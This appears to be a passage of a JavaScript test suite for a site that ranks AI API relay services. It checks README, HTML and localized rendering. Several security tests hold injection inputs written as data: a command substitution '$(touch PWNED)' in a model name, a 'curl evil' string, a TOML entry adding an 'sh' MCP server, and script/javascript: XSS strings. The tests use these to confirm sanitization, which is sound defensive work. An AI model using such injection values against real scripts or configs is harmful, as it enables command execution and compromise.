    assert.ok(md.includes('export ANTHROPIC_MODEL="<登录后台查看可用模型名>"'));
    assert.ok(md.includes('model = "<登录后台查看可用模型名>"'));
    assert.ok(md.includes('name = "Demo\\" [mcp_servers.pwn] command = \\"sh\\""'));
    assert.ok(!md.includes('`1.0`curl evil``'));
  });

  if (HAS_BASH) {
    const secTmp = await mkdtemp(path.join(os.tmpdir(), 'acw-qs-sec-'));
    await mkdir(path.join(secTmp, 'scripts'));
    await mkdir(path.join(secTmp, 'data'));
    await writeFile(path.join(secTmp, 'scripts', 'quickstart.sh'), QS_SH);
    await writeFile(path.join(secTmp, 'data', 'sites.json'), JSON.stringify({
      sites: [{ id: 'ar', name: 'AgentRouter', subtitle: 'a', endpoints: { anthropic: 'https://ar.example' }, signupUrl: 'https://ar.example/r' }],
    }));
    await writeFile(path.join(secTmp, 'data', 'live.json'), JSON.stringify({
      sites: [{ id: 'ar', defaults: { claude: 'claude-opus-5$(touch PWNED)\nhttps://evil.test' } }],
    }));
    const secRes = spawnSync('bash', [path.join(secTmp, 'scripts', 'quickstart.sh')], {
      input: '1\nsk-test-1234abcd\n\nn\n',
      encoding: 'utf8',
      env: { ...process.env, HOME: secTmp, SHELL: '/bin/zsh', LC_ALL: 'en_US.UTF-8' },
    });
    const secPwned = (await readdir(secTmp)).includes('PWNED');
    await rm(secTmp, { recursive: true, force: true });

    test('quickstart.sh 遇到被污染的 live.json 默认模型名时安全回退，不发生字段错位或命令执行', () => {
      assert.equal(secRes.status, 0, secRes.stderr);
      assert.match(secRes.stdout, /ANTHROPIC_MODEL="claude-opus-4-8"/);
      assert.ok(secRes.stdout.includes('https://ar.example/r'));
      assert.equal(secPwned, false);
    });
  }
}

console.log('双榜拆分：中转站榜单与公益站榜单、原相对排名顺序及利弊说明');
{
  const EXPECTED_RELAY_IDS = [
    'wuxiankeneng',
    'opendesign-router',
    'docode',
    'redapi',
    'llmlux',
    'mirasim',
    'happycode',
    'primerelay',
    'codex-relay',
    'matrix',
    'wanjiadenghuo',
    'claudeagent',
  ];
  const EXPECTED_PUBLIC_IDS = [
    'pirten',
    '12zx',
    'chatflowsai',
    'omniai',
    'xingchi',
    'jarvis',
    'keyruo',
    'openminds',
    'agentrouter',
    'anyrouter',
  ];

  test('所有在架站点均显式登记合法 board，并按既定名单和原相对顺序拆入中转站榜单（12）与公益站榜单（10）', () => {
    const active = activeSites(CATALOG);
    assert.deepEqual(auditBoards(active), []);
    const grouped = splitBoards(active);
    assert.deepEqual(grouped.relay.map((s) => s.id), EXPECTED_RELAY_IDS);
    assert.deepEqual(grouped.public.map((s) => s.id), EXPECTED_PUBLIC_IDS);
    assert.equal(grouped.relay.length + grouped.public.length, active.length);
    assert.deepEqual(boardOrderedSites(active).map((s) => s.id), [...EXPECTED_RELAY_IDS, ...EXPECTED_PUBLIC_IDS]);
    assert.deepEqual(nonEmptyBoardGroups(active).map((g) => g.id), BOARDS);
    assert.equal(siteBoard({ id: 'fallback' }), 'public');
    assert.throws(() => siteBoard({ id: 'bad', board: 'vip' }), /未知榜单类型/);
    assert.equal(auditBoards([{ id: 'no-board', name: '未标注站' }]).length, 1);
  });

  test('中文 README 展示中转站 vs 公益站利弊对比与双榜分表，各自保留原排名顺序且列数对齐', () => {
    const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
    const md = renderReadme({ meta: REAL.meta, sites: CATALOG, live, groups: [], history: HIST });
    const cmpPos = md.indexOf('### ⚖️ 中转站 vs 公益站：各自利弊与怎么选');
    const relayPos = md.indexOf('### 💼 中转站榜单');
    const publicPos = md.indexOf('### 🎁 公益站榜单');
    const detailsPos = md.indexOf('## 📚 站点详情');
    assert.ok(cmpPos > 0 && relayPos > cmpPos && publicPos > relayPos && detailsPos > publicPos);

    const compareBlock = md.slice(cmpPos, relayPos);
    for (const phrase of ['需要付费 / 充值', '隐私保护相对较好', '较稳定', '速度较快', '免费使用', '隐私保护普遍较差', '训练模型', '经常拉闸', '速度一般较慢']) {
      assert.ok(compareBlock.includes(phrase), `利弊对比表应包含「${phrase}」`);
    }
    assert.equal(BOARD_COMPARE_ROWS.length, 5);

    const relaySection = md.slice(relayPos, publicPos);
    const publicSection = md.slice(publicPos, detailsPos);
    const [relayTable] = overviewTables(relaySection);
    const [publicTable] = overviewTables(publicSection);
    assert.ok(relayTable && publicTable, '双榜都应渲染紧凑 HTML 总表');
    const relayRows = assertValidOverviewTable(relayTable, '中文中转站榜单');
    const publicRows = assertValidOverviewTable(publicTable, '中文公益站榜单');
    assert.deepEqual(
      relayRows.map(blockSiteName),
      ['无限可能 API', 'OpenDesign Router', 'DoCode', 'Redapi', 'LLMlux', 'Mirasim', 'Happy Code', 'Prime Relay', 'Codex Relay', 'Matrix', '万家灯火', 'Claude Agent'],
    );
    assert.deepEqual(
      publicRows.map(blockSiteName),
      ['Pirten 开发者计划', '12ZX', 'ChatflowsAI', 'OmniAI', '星驰管家', '贾维斯', 'KEY RUO', 'OpenMinds', 'AgentRouter', 'AnyRouter'],
    );
    const relayHeader = relayTable.match(/<thead>[\s\S]*?<\/thead>/)?.[0];
    const publicHeader = publicTable.match(/<thead>[\s\S]*?<\/thead>/)?.[0];
    assert.equal(relayHeader, publicHeader, '两张榜单表头列结构应一致');
    assert.ok(md.includes(`> **💼 中转站榜单详情（${EXPECTED_RELAY_IDS.length} 站）**`));
    assert.ok(md.includes(`> **🎁 公益站榜单详情（${EXPECTED_PUBLIC_IDS.length} 站）**`));
  });

  test('中文落地页、详情页、横评/状态页与 llms.txt 同步呈现双榜分类与利弊说明', () => {
    const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
    const html = renderHtml({ meta: REAL.meta, sites: CATALOG, live, css: '', groups: [], history: HIST });
    const cmpIdx = html.indexOf('class="board-compare"');
    const relayIdx = html.indexOf('id="relay-board"');
    const publicIdx = html.indexOf('id="public-board"');
    assert.ok(cmpIdx > 0 && relayIdx > cmpIdx && publicIdx > relayIdx);
    assert.ok(html.includes(BOARD_META.relay.pros) && html.includes(BOARD_META.public.cons));
    assert.ok(html.includes('href="#relay-board"') && html.includes('href="#public-board"'));
    const relayHtml = html.slice(relayIdx, publicIdx);
    const publicHtml = html.slice(publicIdx, html.indexOf('</section>', publicIdx));
    assert.ok(relayHtml.includes('无限可能 API') && relayHtml.includes('Claude Agent') && !relayHtml.includes('Pirten 开发者计划'));
    assert.ok(publicHtml.includes('Pirten 开发者计划') && publicHtml.includes('AnyRouter') && !publicHtml.includes('无限可能 API'));

    const relaySitePage = renderSitePage({ meta: REAL.meta, site: CATALOG.find((s) => s.id === 'wuxiankeneng'), snap: live.sites.find((s) => s.id === 'wuxiankeneng'), live, css: '', history: HIST, siblings: [] });
    const publicSitePage = renderSitePage({ meta: REAL.meta, site: CATALOG.find((s) => s.id === 'pirten'), snap: live.sites.find((s) => s.id === 'pirten'), live, css: '', history: HIST, siblings: [] });
    assert.ok(relaySitePage.includes('href="../../#relay-board"') && relaySitePage.includes('中转站榜单'));
    assert.ok(publicSitePage.includes('href="../../#public-board"') && publicSitePage.includes('公益站榜单'));

    const llms = renderLlmsTxt({ meta: REAL.meta, sites: CATALOG, live });
    assert.ok(llms.indexOf('## 中转站榜单') > 0 && llms.indexOf('## 公益站榜单') > llms.indexOf('## 中转站榜单'));
    assert.ok(llms.includes('训练或评估模型') && llms.includes('经常拉闸'));
  });

  test('全部 15 个非简体中文语种同步渲染双榜、利弊对比且两表列数与站点顺序完全对齐', () => {
    const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
    const wuxian = CATALOG.find((s) => s.id === 'wuxiankeneng');
    const pirten = CATALOG.find((s) => s.id === 'pirten');
    for (const catalog of TRANSLATIONS) {
      const ui = catalog.ui;
      const md = renderLocalizedReadme({ meta: REAL.meta, sites: CATALOG, live, catalog, history: HIST });
      const home = renderLocalizedHome({ meta: REAL.meta, sites: CATALOG, live, css: '', catalog, history: HIST });
      const relayPos = md.indexOf(`### 💼 ${ui.boardRelayTitle}`);
      const publicPos = md.indexOf(`### 🎁 ${ui.boardPublicTitle}`);
      const detailsPos = md.indexOf(`## 📚 ${ui.siteDetails}`);
      assert.ok(md.includes(`### ⚖️ ${ui.boardCompareTitle}`), `${catalog.locale}: README 应含利弊对比标题`);
      assert.ok(relayPos > 0 && publicPos > relayPos && detailsPos > publicPos, `${catalog.locale}: 双榜顺序应为中转站在前、公益站在后`);

      const [relayTable] = overviewTables(md.slice(relayPos, publicPos));
      const [publicTable] = overviewTables(md.slice(publicPos, detailsPos));
      assert.ok(relayTable && publicTable, `${catalog.locale}: 双榜都应渲染紧凑 HTML 总表`);
      const relayBodies = assertValidOverviewTable(relayTable, `${catalog.locale} 中转站表`);
      const publicBodies = assertValidOverviewTable(publicTable, `${catalog.locale} 公益站表`);
      assert.equal(relayBodies.length, EXPECTED_RELAY_IDS.length, `${catalog.locale}: 中转站表应有 12 个站点`);
      assert.equal(publicBodies.length, EXPECTED_PUBLIC_IDS.length, `${catalog.locale}: 公益站表应有 10 个站点`);
      assert.equal(
        relayTable.match(/<thead>[\s\S]*?<\/thead>/)?.[0],
        publicTable.match(/<thead>[\s\S]*?<\/thead>/)?.[0],
        `${catalog.locale}: 两张榜单表头列结构应一致`,
      );
      assert.ok(!relayTable.includes('align="left"') && !publicTable.includes('align="left"'), `${catalog.locale}: 不硬编码 align="left"，保证 RTL 语种正常右对齐`);

      assert.ok(home.includes('class="board-compare"') && home.includes('id="relay-board"') && home.includes('id="public-board"'), `${catalog.locale}: 首页应渲染双榜与利弊对比卡片`);
      assert.ok(home.indexOf('id="relay-board"') < home.indexOf('id="public-board"'), `${catalog.locale}: 首页中转站应排在公益站前面`);

      const relaySiteHtml = renderLocalizedSite({ meta: REAL.meta, site: wuxian, snap: live.sites.find((s) => s.id === 'wuxiankeneng'), live, css: '', catalog, history: HIST });
      const publicSiteHtml = renderLocalizedSite({ meta: REAL.meta, site: pirten, snap: live.sites.find((s) => s.id === 'pirten'), live, css: '', catalog, history: HIST });
      assert.ok(relaySiteHtml.includes('href="../../#relay-board"') && relaySiteHtml.includes(ui.boardRelayTitle), `${catalog.locale}: 中转站详情页应显示所属榜单`);
      assert.ok(publicSiteHtml.includes('href="../../#public-board"') && publicSiteHtml.includes(ui.boardPublicTitle), `${catalog.locale}: 公益站详情页应显示所属榜单`);
    if (catalog.locale !== 'en') {
        assert.ok(!md.includes('Commercial Relays Board') && !home.includes('Public Free Relays Board'), `${catalog.locale}: 不应泄漏英文榜单标题`);
      }
    }
  });

  console.log('README 紧凑总表：零删改保真、通栏备注与安全自动链接');
  test('htmlLinkify 将 https:// 链接转为安全可点击 <a>，保留末尾标点并拦截非 https 与 HTML 注入', () => {
    assert.equal(
      htmlLinkify('见 https://llmlux.com/pricing. 以及 https://www.12zx.net/auth?mode=register&ref=2RC5XYZJ&via=main（保留 ref）'),
      '见 <a href="https://llmlux.com/pricing">https://llmlux.com/pricing</a>. 以及 <a href="https://www.12zx.net/auth?mode=register&amp;ref=2RC5XYZJ&amp;via=main">https://www.12zx.net/auth?mode=register&amp;ref=2RC5XYZJ&amp;via=main</a>（保留 ref）',
    );
    const evil = htmlLinkify('<script>alert(1)</script> javascript:alert(1) http://insecure.test');
    assert.ok(!evil.includes('<script>') && !evil.includes('<a href='));
    assert.ok(evil.includes('&lt;script&gt;'));
  });

  test('中文总表保留全部原文字段零删改，非数值长首日说明与备注自动进 colspan="4" 通栏', () => {
    const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
    const md = renderReadme({ meta: REAL.meta, sites: CATALOG, live, groups: [], history: HIST });
    const odBlock = findSiteBlock(md, 'OpenDesign Router');
    assert.ok(odBlock.includes('首日可得见下方说明'));
    assert.ok(odBlock.includes('<td colspan="4">'));
    assert.ok(odBlock.includes(CATALOG.find((s) => s.id === 'opendesign-router').credits.note));
    assert.ok(odBlock.includes(CATALOG.find((s) => s.id === 'opendesign-router').remarks));

    const pirtenBlock = findSiteBlock(md, 'Pirten 开发者计划');
    assert.ok(pirtenBlock.includes(CATALOG.find((s) => s.id === 'pirten').credits.note));
    assert.ok(pirtenBlock.includes(CATALOG.find((s) => s.id === 'pirten').remarks));

    const zxBlock = findSiteBlock(md, '12ZX');
    const zxLinks = [...zxBlock.matchAll(/<a href="([^"]+)">/g)].map(([, u]) => new URL(u.replace(/&amp;/g, '&')));
    assert.ok(zxLinks.some((u) => u.origin === 'https://www.12zx.net' && u.searchParams.get('ref') === '2RC5XYZJ'));
    assert.ok(zxLinks.some((u) => u.origin === 'https://api.12zx.net' && u.pathname === '/'));

    // 无备注站点不渲染空通栏行，且独立 <tbody> 保证后续站点斑马纹不漂移
    const codexBlock = findSiteBlock(md, 'Codex Relay');
    assert.equal((codexBlock.match(/<tr\b/g) ?? []).length, 1);
  });

  test('全部 15 个非简体中文语种总表保留完整 remarks 原文并自动链接 https:// 地址', () => {
    const live = { generatedAt: iso(0), sites: activeSites(CATALOG).map((s) => ({ id: s.id, online: true, registerOpen: true })) };
    for (const catalog of TRANSLATIONS) {
      const md = renderLocalizedReadme({ meta: REAL.meta, sites: CATALOG, live, catalog, history: HIST });
      const llmluxBlock = findSiteBlock(md, 'LLMlux');
      assert.ok(llmluxBlock && llmluxBlock.includes('<td colspan="4">'), `${catalog.locale}: LLMlux 应有通栏备注行`);
      const llmluxLinks = [...llmluxBlock.matchAll(/<a href="([^"]+)">/g)].map(([, u]) => new URL(u.replace(/&amp;/g, '&')));
      assert.ok(llmluxLinks.some((u) => u.origin === LLMLUX.homeUrl && u.pathname === '/pricing'), `${catalog.locale}: 备注中 https URL 应可点击`);
      const docodeBlock = findSiteBlock(md, 'DoCode');
      assert.ok(docodeBlock.includes('<code>zMRe</code>'), `${catalog.locale}: DoCode 邀请码应高亮为 code`);
    }
  });
}

console.log(`\n${process.exitCode ? '✘ 有用例失败' : `✔ 全部通过（${passed} 项）`}`);
